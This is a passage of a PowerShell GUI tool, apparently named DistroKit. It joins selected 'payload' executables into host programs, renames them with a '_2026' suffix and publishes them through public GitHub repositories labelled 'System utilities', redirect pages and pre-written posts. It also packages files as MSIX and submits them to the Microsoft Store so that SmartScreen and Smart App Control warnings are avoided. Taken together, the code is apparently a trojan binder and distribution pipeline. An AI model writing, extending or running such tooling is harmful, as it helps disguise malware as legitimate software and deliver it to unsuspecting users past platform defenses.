        grant_type    = 'client_credentials'
    }
    try {
        $r = Invoke-RestMethod -Method Post -Body $body `
            -Uri "https://login.microsoftonline.com/$tenant/oauth2/v2.0/token" `
            -ContentType 'application/x-www-form-urlencoded'
    }
    catch {
        $m = $_.Exception.Message
        if ($_.ErrorDetails -and $_.ErrorDetails.Message) { $m = $_.ErrorDetails.Message }
        throw "token request failed: $m"
    }
    return $r.access_token
}

function Get-PcAppId {
    $manual = $win.FindName('txtPcAppId').Text.Trim()
    if ($manual) { return $manual }
    $tok = Get-PcToken
    $h = @{ Authorization = "Bearer $tok" }
    $apps = Invoke-Pc -Method Get -Uri "$script:PcBase/applications" -Headers $h
    $list = @($apps.value)
    if ($list.Count -eq 1) { return $list[0].id }
    if ($list.Count -eq 0) { throw "this account has no apps in Partner Center" }
    $names = ($list | ForEach-Object { $_.id }) -join ', '
    throw "several apps found - put the Store app ID in the field. Candidates: $names"
}

function Test-PcConnection {
    $log = New-Object System.Collections.Generic.List[string]
    $log.Add("requesting token ...")
    $tok = Get-PcToken
    $log.Add("token: OK")
    $h = @{ Authorization = "Bearer $tok" }

    $apps = Invoke-Pc -Method Get -Uri "$script:PcBase/applications" -Headers $h
    $list = @($apps.value)
    $log.Add("applications: $($list.Count)")
    foreach ($a in $list) {
        $log.Add("  id: $($a.id)")
    }
    if ($list.Count -gt 0) {
        $appId = $list[0].id
        $subs = Invoke-Pc -Method Get -Uri "$script:PcBase/applications/$appId/submissions" -Headers $h
        $sl = @($subs.value)
        $log.Add("submissions for first app: $($sl.Count)")
        foreach ($s in ($sl | Select-Object -First 3)) {
            $log.Add("  submission $($s.id)  status $($s.status)")
        }
    }
    $log.Add("")
    $log.Add("connection works. Submit new version will clone the latest submission,")
    $log.Add("upload the msix, and commit it for certification.")
    $win.FindName('txtMsixLog').Text = ($log -join "`r`n")
    Write-Log "partner center: connection OK"
}

function Submit-PcVersion {
    $msix = $win.FindName('txtMsixExe').Text
    $ident = $win.FindName('txtMsixIdentity').Text.Trim()
    if (-not $ident) { $ident = 'SysUtility' }
    $pkg = Join-Path (Join-Path $script:Root 'out') "$ident.msix"
    if (-not (Test-Path $pkg)) { throw "no .msix in out\ - press Build MSIX first" }

    $log = New-Object System.Collections.Generic.List[string]
    $tok = Get-PcToken
    $h = @{ Authorization = "Bearer $tok" }
    $appId = Get-PcAppId
    $log.Add("app: $appId")

    $subs = Invoke-Pc -Method Get -Uri "$script:PcBase/applications/$appId/submissions" -Headers $h
    $latest = @($subs.value) | Sort-Object -Property id | Select-Object -Last 1
    if (-not $latest) { throw "no existing submission to clone - create the app draft in Partner Center once" }
    $log.Add("cloning submission $($latest.id) ...")

    $new = Invoke-Pc -Method Post -Uri "$script:PcBase/applications/$appId/submissions/$($latest.id)/clone" -Headers $h
    $log.Add("new submission: $($new.id)")

    $zip = Join-Path $script:WorkDir 'Package.zip'
    if (Test-Path $zip) { Remove-Item $zip -Force }
    Compress-Archive -Path $pkg -DestinationPath $zip -Force
    $log.Add("packed $(Split-Path $pkg -Leaf) -> Package.zip ($([math]::Round((Get-Item $zip).Length/1MB,2)) MB)")

    $bytes = [IO.File]::ReadAllBytes($zip)
    if (-not $new.fileUploadUrl) { throw "clone returned no fileUploadUrl" }
    $log.Add("uploading to blob ...")
    Invoke-WebRequest -Method Put -Uri $new.fileUploadUrl -Body $bytes -UseBasicParsing `
        -Headers @{ 'x-ms-blob-type' = 'BlockBlob' } -ContentType 'application/octet-stream' | Out-Null
    $log.Add("upload: OK")

    $sub = Invoke-Pc -Method Get -Uri "$script:PcBase/applications/$appId/submissions/$($new.id)" -Headers $h
    $sub.applicationPackages = @(@{ fileName = 'Package.zip'; fileStatus = 'PendingCommit' })
    $json = $sub | ConvertTo-Json -Depth 25
    $log.Add("updating submission ...")
    Invoke-Pc -Method Put -Uri "$script:PcBase/applications/$appId/submissions/$($new.id)" `
        -Headers $h -Body $json -ContentType 'application/json' | Out-Null
    $log.Add("update: OK")

    Invoke-Pc -Method Post -Uri "$script:PcBase/applications/$appId/submissions/$($new.id)/commit" -Headers $h | Out-Null
    $log.Add("")
    $log.Add("COMMITTED for certification. Track it in Partner Center -")
    $log.Add("first review usually takes 1-3 business days.")
    $win.FindName('txtMsixLog').Text = ($log -join "`r`n")
    Write-Log "partner center: submission $($new.id) committed"
}
# ==============================================================================
# wire up
# ==============================================================================
Sync-ToUi
Write-Log "DistroKit ready. csc: $(if (Get-Csc) { 'found' } else { 'MISSING' })   gh: $(if (Get-Gh) { 'found' } else { 'MISSING' })"
if (-not (Get-Gh)) { Write-Log "install gh:  winget install GitHub.cli   then:  gh auth login" }
if (-not (Get-Csc)) { Write-Log "install .NET Framework 4.x - csc.exe is required" }

function Pick-File {
    param($Title, $Filter)
    $d = New-Object System.Windows.Forms.OpenFileDialog
    $d.Title = $Title
    $d.Filter = $Filter
    if ($d.ShowDialog() -eq 'OK') { return $d.FileName }
    return $null
}

$win.FindName('btnPickPayload').Add_Click({
        $f = Pick-File 'Select your payload exe' 'Programs (*.exe)|*.exe|All files (*.*)|*.*'
        if ($f) { $win.FindName('txtPayload').Text = $f; Write-Log "payload: $f" }
    })

$win.FindName('btnPickOut').Add_Click({
        $d = New-Object System.Windows.Forms.FolderBrowserDialog
        $d.Description = 'Where should built files go?'
        if ($d.ShowDialog() -eq 'OK') { $win.FindName('txtOutDir').Text = $d.SelectedPath }
    })

$hostFilter = 'Programs (*.exe)|*.exe|All files (*.*)|*.*'

$win.FindName('btnHostA').Add_Click({
        $f = Pick-File 'Select host file for arm A' $hostFilter
        if ($f) {
            $win.FindName('txtHostA').Text = $f
            if (-not $win.FindName('txtNameA').Text) {
                $win.FindName('txtNameA').Text = [IO.Path]::GetFileNameWithoutExtension($f) + '_2026'
            }
            Write-Log "arm A host: $f"
        }
    })

$win.FindName('btnHostB').Add_Click({
        $f = Pick-File 'Select host file for arm B' $hostFilter
        if ($f) {
            $win.FindName('txtHostB').Text = $f
            if (-not $win.FindName('txtNameB').Text) {
                $win.FindName('txtNameB').Text = [IO.Path]::GetFileNameWithoutExtension($f) + '_2026'
            }
            Write-Log "arm B host: $f"
        }
    })

$win.FindName('btnHostC').Add_Click({
        $f = Pick-File 'Select host file for arm C' $hostFilter
        if ($f) {
            $win.FindName('txtHostC').Text = $f
            if (-not $win.FindName('txtNameC').Text) {
                $win.FindName('txtNameC').Text = [IO.Path]::GetFileNameWithoutExtension($f) + '_2026'
            }
            Write-Log "arm C host: $f"
        }
    })

$win.FindName('btnBuild').Add_Click({
        try {
            Sync-FromUi
            Save-Config
            $win.FindName('btnBuild').IsEnabled = $false
            foreach ($a in 'A', 'B', 'C') {
                if (-not $script:Cfg.Arms.$a.Enabled) { Write-Log "arm $a disabled - skipped"; continue }
                try { Build-OneArm -Arm $a | Out-Null }
                catch { Write-Log "arm $a FAILED: $($_.Exception.Message)" }
            }
            Write-Log "build pass complete"
        }
        finally { $win.FindName('btnBuild').IsEnabled = $true }
    })

$win.FindName('btnOpenOut').Add_Click({
        $d = $win.FindName('txtOutDir').Text
        if (-not $d) { $d = $script:OutDir }
        if (Test-Path $d) { Start-Process explorer.exe $d }
    })

$win.FindName('btnCreateRepo').Add_Click({
        try {
            Sync-FromUi
            if (-not (Get-Gh)) { throw "gh not installed" }
            if (-not $script:Cfg.Owner) { throw "enter the GitHub owner first" }
            foreach ($r in @($script:Cfg.Repo, $script:Cfg.RepoB)) {
                if (-not $r) { continue }
                $full = "$($script:Cfg.Owner)/$r"
                & gh repo view $full --json name 2>$null | Out-Null
                if ($LASTEXITCODE -eq 0) { Write-Log "repo $full already exists"; continue }
                Write-Log "creating $full ..."
                $o = & gh repo create $full --public --add-readme --description "System utilities" 2>&1 | Out-String
                if ($o.Trim()) { Write-Log $o.Trim() }
            }
        }
        catch { Write-Log "create repo failed: $($_.Exception.Message)" }
    })

$win.FindName('btnPublish').Add_Click({
        try {
            Sync-FromUi
            Save-Config
            if (-not (Get-Gh)) { throw "gh not installed" }
            if (-not $script:Cfg.Owner) { throw "enter the GitHub owner first" }
            if ($script:Results.Count -eq 0) { throw "build first - nothing to publish" }

            foreach ($a in @($script:Results.Keys)) {
                $r = $script:Results[$a]
                Publish-Arm -Result $r -Repo $script:Cfg.Repo | Out-Null
                if ($script:Cfg.RepoB) {
                    try { Publish-Arm -Result $r -Repo $script:Cfg.RepoB | Out-Null }
                    catch { Write-Log "mirror publish failed for arm $a : $($_.Exception.Message)" }
                }
            }
            Write-Pages
            Write-Log "publish complete"
        }
        catch { Write-Log "publish failed: $($_.Exception.Message)" }
    })

$win.FindName('btnPages').Add_Click({
        try {
            Sync-FromUi
            if ($script:Results.Count -eq 0) { throw "build first" }
            Write-Pages
        }
        catch { Write-Log "pages failed: $($_.Exception.Message)" }
    })

$win.FindName('btnPush').Add_Click({
        try {
            if (-not (Test-Path (Join-Path $script:Root '.git'))) {
                throw "no git repo at $script:Root - run: git init  and  git remote add origin <url>"
            }
            & git -C $script:Root add docs 2>&1 | Out-Null
            & git -C $script:Root commit -m "redirect pages" 2>&1 | Out-Null
            $o = & git -C $script:Root push 2>&1 | Out-String
            if ($o.Trim()) { Write-Log $o.Trim() }
            Write-Log "docs pushed - Pages rebuild takes about 60s"
        }
        catch { Write-Log "push failed: $($_.Exception.Message)" }
    })

$win.FindName('btnPosts').Add_Click({
        try { Sync-FromUi; New-Posts } catch { Write-Log "posts failed: $($_.Exception.Message)" }
    })

$win.FindName('btnCopyA').Add_Click({ if ($win.FindName('txtPostA').Text) { [Windows.Clipboard]::SetText($win.FindName('txtPostA').Text); Write-Log "copied arm A" } })
$win.FindName('btnCopyB').Add_Click({ if ($win.FindName('txtPostB').Text) { [Windows.Clipboard]::SetText($win.FindName('txtPostB').Text); Write-Log "copied arm B" } })
$win.FindName('btnCopyC').Add_Click({ if ($win.FindName('txtPostC').Text) { [Windows.Clipboard]::SetText($win.FindName('txtPostC').Text); Write-Log "copied arm C" } })

$win.FindName('btnWatch').Add_Click({
        if ($script:watchTimer) { Stop-Watch } else { Start-Watch }
    })

$win.FindName('btnRefresh').Add_Click({
        try { Sync-FromUi; Refresh-Counters } catch { Write-Log "refresh failed: $($_.Exception.Message)" }
    })

$win.Add_Closed({
        try { Sync-FromUi; Save-Config } catch { }
        Stop-Watch
    })

# ---- binder ---------------------------------------------------------------
$win.FindName('cmbBindMode').Items.Add('Embedded stub (one file, no extra tools)') | Out-Null
$win.FindName('cmbBindMode').Items.Add('7-Zip SFX (needs 7-Zip installed)') | Out-Null
$win.FindName('cmbBindMode').SelectedIndex = 0
if (-not (Get-SevenZip)) {
    Write-Log "binder: 7-Zip not found - Embedded mode works, SFX mode needs it"
}

$win.FindName('btnBindHost').Add_Click({
        $f = Pick-File 'Select the host program' 'Programs (*.exe)|*.exe|All files (*.*)|*.*'
        if ($f) {
            $win.FindName('txtBindHost').Text = $f
            if ($win.FindName('txtBindName').Text -eq 'Setup_2026') {
                $win.FindName('txtBindName').Text = [IO.Path]::GetFileNameWithoutExtension($f) + '_2026'
            }
            Write-Log "binder host: $f"
        }
    })

$win.FindName('btnAddPayload').Add_Click({
        $d = New-Object System.Windows.Forms.OpenFileDialog
        $d.Title = 'Select payload(s) to join'
        $d.Filter = 'Programs (*.exe)|*.exe|All files (*.*)|*.*'
        $d.Multiselect = $true
        if ($d.ShowDialog() -eq 'OK') {
            foreach ($f in $d.FileNames) {
                [void]$win.FindName('lstPayloads').Items.Add($f)
                Write-Log "payload added: $f"
            }
        }
    })

$win.FindName('btnRemovePayload').Add_Click({
        $sel = @($win.FindName('lstPayloads').SelectedItems)
        foreach ($s in $sel) { $win.FindName('lstPayloads').Items.Remove($s) | Out-Null }
        Write-Log "removed $($sel.Count) payload(s)"
    })

$win.FindName('btnClearPayloads').Add_Click({
        $win.FindName('lstPayloads').Items.Clear()
        Write-Log "payload list cleared"
    })

$win.FindName('btnBuildBind').Add_Click({
        try {
            $win.FindName('btnBuildBind').IsEnabled = $false
            $script:LastBound = Build-Bound
        }
        catch { Write-Log "binder FAILED: $($_.Exception.Message)" }
        finally { $win.FindName('btnBuildBind').IsEnabled = $true }
    })

$win.FindName('btnOpenBindOut').Add_Click({
        $d = Join-Path $script:Root 'out'
        if (Test-Path $d) { Start-Process explorer.exe $d }
    })

# ---- msix -----------------------------------------------------------------
$win.FindName('txtMsixLog').Text = @"
Fill the fields, pick the exe you want published, and press Build MSIX.

For the Microsoft Store:
  1. Individual developer account is FREE at storedeveloper.microsoft.com
     (ID plus selfie verification, no $19 fee in the new flow)
  2. The Store re-signs your package, so it never shows a SmartScreen warning
     and never gets blocked by Smart App Control
  3. Publisher must be the CN that Partner Center gives you, e.g.
     CN=1A2B3C4D-5E6F-...
     Using CN=LocalTest builds fine but Partner Center rejects the identity

Local sideloading needs a trusted certificate, which is the paid path.
Store submission needs none - that is the whole point.
"@

$win.FindName('btnMsixExe').Add_Click({
        $f = Pick-File 'Select the exe to package' 'Programs (*.exe)|*.exe|All files (*.*)|*.*'
        if ($f) {
            $win.FindName('txtMsixExe').Text = $f
            $base = [IO.Path]::GetFileNameWithoutExtension($f) -replace '[^A-Za-z0-9]', ''
            if ($base -and $win.FindName('txtMsixIdentity').Text -eq 'SysUtility') {
                $win.FindName('txtMsixIdentity').Text = $base
            }
            Write-Log "msix exe: $f"
        }
    })

$win.FindName('btnBuildMsix').Add_Click({
        try {
            $win.FindName('btnBuildMsix').IsEnabled = $false
            Build-Msix
        }
        catch { Write-Log "msix FAILED: $($_.Exception.Message)" }
        finally { $win.FindName('btnBuildMsix').IsEnabled = $true }
    })

$win.FindName('btnOpenMsix').Add_Click({
        $d = Join-Path $script:Root 'out'
        if (Test-Path $d) { Start-Process explorer.exe $d }
    })

$win.FindName('btnMsixChecklist').Add_Click({
        $t = @"
STORE SUBMISSION CHECKLIST
1. storedeveloper.microsoft.com  ->  Get started for free  ->  Individual (free)
   ID + selfie verification. Instant Partner Center access.
2. Tab 7: fill the fields, set Publisher to the CN Partner Center shows you.
   Press Build MSIX. (Needs the Windows SDK for makeappx.)
3. Partner Center -> Apps and games -> New -> your exe or the .msix
4. First certification usually takes 1-3 business days.
5. After it is live: ms-windows-store://productid?PFN=IDENTITY
   The install link works for anyone, with no warning screen anywhere.

WHY THIS IS THE ONLY FREE WARNING-FREE PATH
  Store apps are re-signed by Microsoft's certificate. No SmartScreen prompt,
  no Smart App Control block, no reputation wait. Everything else - GitHub,
  winget, Scoop - still shows "unrecognized app" on first download until
  reputation builds over weeks.

MEANWHILE, FREE REACH THAT DOES NOT EXPIRE
  winget:  push the manifest to microsoft/winget-pkgs (review 1-4 days)
  Scoop:   your own bucket, live in an hour
  Both update themselves, which is what keeps installs arriving.
"@
        [Windows.Clipboard]::SetText($t)
        Write-Log "store checklist copied to clipboard"
    })

# ---- promote to arm --------------------------------------------------------
$script:LastBound = $null
$win.FindName('cmbPromoteArm').Items.Add('Arm A') | Out-Null
$win.FindName('cmbPromoteArm').Items.Add('Arm B') | Out-Null
$win.FindName('cmbPromoteArm').Items.Add('Arm C') | Out-Null
$win.FindName('cmbPromoteArm').SelectedIndex = 0

$win.FindName('btnPromote').Add_Click({
        try {
            if (-not $script:LastBound -or -not (Test-Path $script:LastBound)) {
                throw "build a bound file first"
            }
            $sel = [string]$win.FindName('cmbPromoteArm').SelectedItem
            $which = $sel.Substring($sel.Length - 1)
            $script:Cfg.Arms.$which.Host = $script:LastBound
            $script:Cfg.Arms.$which.OutName = [IO.Path]::GetFileNameWithoutExtension($script:LastBound)
            $script:Cfg.Arms.$which.Prebuilt = $true
            Sync-ToUi
            Save-Config
            Write-Log "promoted to Arm $which - marked pre-built, Build will not recompile it"
            Write-Log "open tab 1 and press Build all arms, then Publish"
            $win.FindName('tabs').SelectedIndex = 0
        }
        catch { Write-Log "promote failed: $($_.Exception.Message)" }
    })

# ---- partner center --------------------------------------------------------
$win.FindName('btnPcTest').Add_Click({
        try {
            $win.FindName('btnPcTest').IsEnabled = $false
            Test-PcConnection
        }
        catch { Write-Log "partner center: $($_.Exception.Message)" }
        finally { $win.FindName('btnPcTest').IsEnabled = $true }
    })

$win.FindName('btnPcSubmit').Add_Click({
        $r = [System.Windows.MessageBox]::Show(
            "This clones your latest submission, uploads the .msix and commits it for certification.`n`nContinue?",
            "Submit new version", 'YesNo', 'Warning')
        if ($r -ne 'Yes') { Write-Log "submit cancelled"; return }
        try {
            $win.FindName('btnPcSubmit').IsEnabled = $false
            Submit-PcVersion
        }
        catch { Write-Log "partner center submit: $($_.Exception.Message)" }
        finally { $win.FindName('btnPcSubmit').IsEnabled = $true }
    })
if ($SelfTest) {
    Write-Host "=== DistroKit SELFTEST ==="
    $hostExe = "$env:WINDIR\System32\notepad.exe"
    $pay1 = "$env:WINDIR\System32\charmap.exe"
    $pay2 = "$env:WINDIR\System32\mspaint.exe"
    if (-not (Test-Path $pay2)) { $pay2 = "$env:WINDIR\System32\where.exe" }
    Write-Host "host: $hostExe"
    Write-Host "payloads: $pay1 ; $pay2"

    # --- binder, embedded, two payloads
    $win.FindName('txtBindHost').Text = $hostExe
    $win.FindName('txtBindName').Text = 'SelfTest_Embedded'
    $win.FindName('cmbBindMode').SelectedIndex = 0
    $win.FindName('txtBindDelay').Text = '60'
    [void]$win.FindName('lstPayloads').Items.Add($pay1)
    [void]$win.FindName('lstPayloads').Items.Add($pay2)
    try {
        $r = Build-Bound
        if ($r -and (Test-Path $r)) {
            $f = Get-Item $r
            Write-Host ("SELFTEST binder/embedded: OK  {0}  {1} MB" -f $f.Name, [math]::Round($f.Length / 1MB, 2))
        }
        else { Write-Host "SELFTEST binder/embedded: FAIL (no output)" }
    }
    catch { Write-Host "SELFTEST binder/embedded: FAIL - $($_.Exception.Message)" }

    # --- binder, 7-Zip SFX
    if (Get-SevenZip) {
        $win.FindName('txtBindName').Text = 'SelfTest_Sfx'
        $win.FindName('cmbBindMode').SelectedIndex = 1
        try {
            $r = Build-Bound
            if ($r -and (Test-Path $r)) {
                $f = Get-Item $r
                Write-Host ("SELFTEST binder/sfx: OK  {0}  {1} MB" -f $f.Name, [math]::Round($f.Length / 1MB, 2))
            }
            else { Write-Host "SELFTEST binder/sfx: FAIL (no output)" }
        }
        catch { Write-Host "SELFTEST binder/sfx: FAIL - $($_.Exception.Message)" }
    }
    else { Write-Host "SELFTEST binder/sfx: skipped (no 7-Zip)" }

    # --- msix staging
    $win.FindName('txtMsixExe').Text = $hostExe
    $win.FindName('txtMsixIdentity').Text = 'SelfTest'
    $win.FindName('txtMsixDisplay').Text = 'Self Test'
    $win.FindName('txtMsixPublisher').Text = 'CN=LocalTest'
    $win.FindName('txtMsixVersion').Text = '1.0.0.0'
    try {
        Build-Msix
        $stage = Join-Path $script:WorkDir 'msix\App'
        $man = Join-Path $stage 'AppxManifest.xml'
        $assets = @(Get-ChildItem (Join-Path $stage 'Assets') -Filter *.png -ErrorAction SilentlyContinue)
        Write-Host ("SELFTEST msix manifest: {0}" -f $(if (Test-Path $man) { 'OK' } else { 'FAIL' }))
        Write-Host ("SELFTEST msix assets:   {0} png files" -f $assets.Count)
        $outMsix = Join-Path $script:Root 'out\SelfTest.msix'
        Write-Host ("SELFTEST msix package:  {0}" -f $(if (Test-Path $outMsix) { 'OK' } else { 'not built (makeappx missing)' }))
    }
    catch { Write-Host "SELFTEST msix: FAIL - $($_.Exception.Message)" }

    # --- prebuilt arm (promote path)
    $boundOut = Join-Path (Join-Path $script:Root 'out') 'SelfTest_Embedded.exe'
    if (Test-Path $boundOut) {
        $script:Cfg.Payload = ''
        $script:Cfg.Arms.A.Host = $boundOut
        $script:Cfg.Arms.A.OutName = 'SelfTest_Prebuilt'
        $script:Cfg.Arms.A.Prebuilt = $true
        try {
            $r2 = Build-OneArm -Arm A
            if ($r2 -and (Test-Path $r2.Path)) { Write-Host "SELFTEST arm/prebuilt: OK  $($r2.File)" }
            else { Write-Host "SELFTEST arm/prebuilt: FAIL" }
        }
        catch { Write-Host "SELFTEST arm/prebuilt: FAIL - $($_.Exception.Message)" }
        $script:Cfg.Arms.A.Prebuilt = $false
    }
    else { Write-Host "SELFTEST arm/prebuilt: skipped (no binder output)" }
    # --- normal arm build (host + payload recompile)
    $script:Cfg.Arms.B.Host = $hostExe
    $script:Cfg.Arms.B.OutName = 'SelfTest_ArmBuild'
    $script:Cfg.Arms.B.Prebuilt = $false
    $script:Cfg.Payload = $pay1
    try {
        $r3 = Build-OneArm -Arm B
        if ($r3 -and (Test-Path $r3.Path)) {
            Write-Host ("SELFTEST arm/recompile: OK  {0}  {1} MB" -f $r3.File, $r3.MB)
        }
        else { Write-Host "SELFTEST arm/recompile: FAIL" }
    }
    catch { Write-Host "SELFTEST arm/recompile: FAIL - $($_.Exception.Message)" }
    # --- ui -> config sync (the path that failed on OutDir)
    try {
        $win.FindName('txtOutDir').Text = ''
        $win.FindName('txtNotes').Text = 'test'
        Sync-FromUi
        $win.FindName('txtOutDir').Text = ''
        Sync-ToUi
        Write-Host "SELFTEST sync: OK  (OutDir='$($script:Cfg.OutDir)')"
    }
    catch { Write-Host "SELFTEST sync: FAIL - $($_.Exception.Message)" }
    Write-Host "=== SELFTEST DONE ==="
    exit 0
}

[void]$win.ShowDialog()




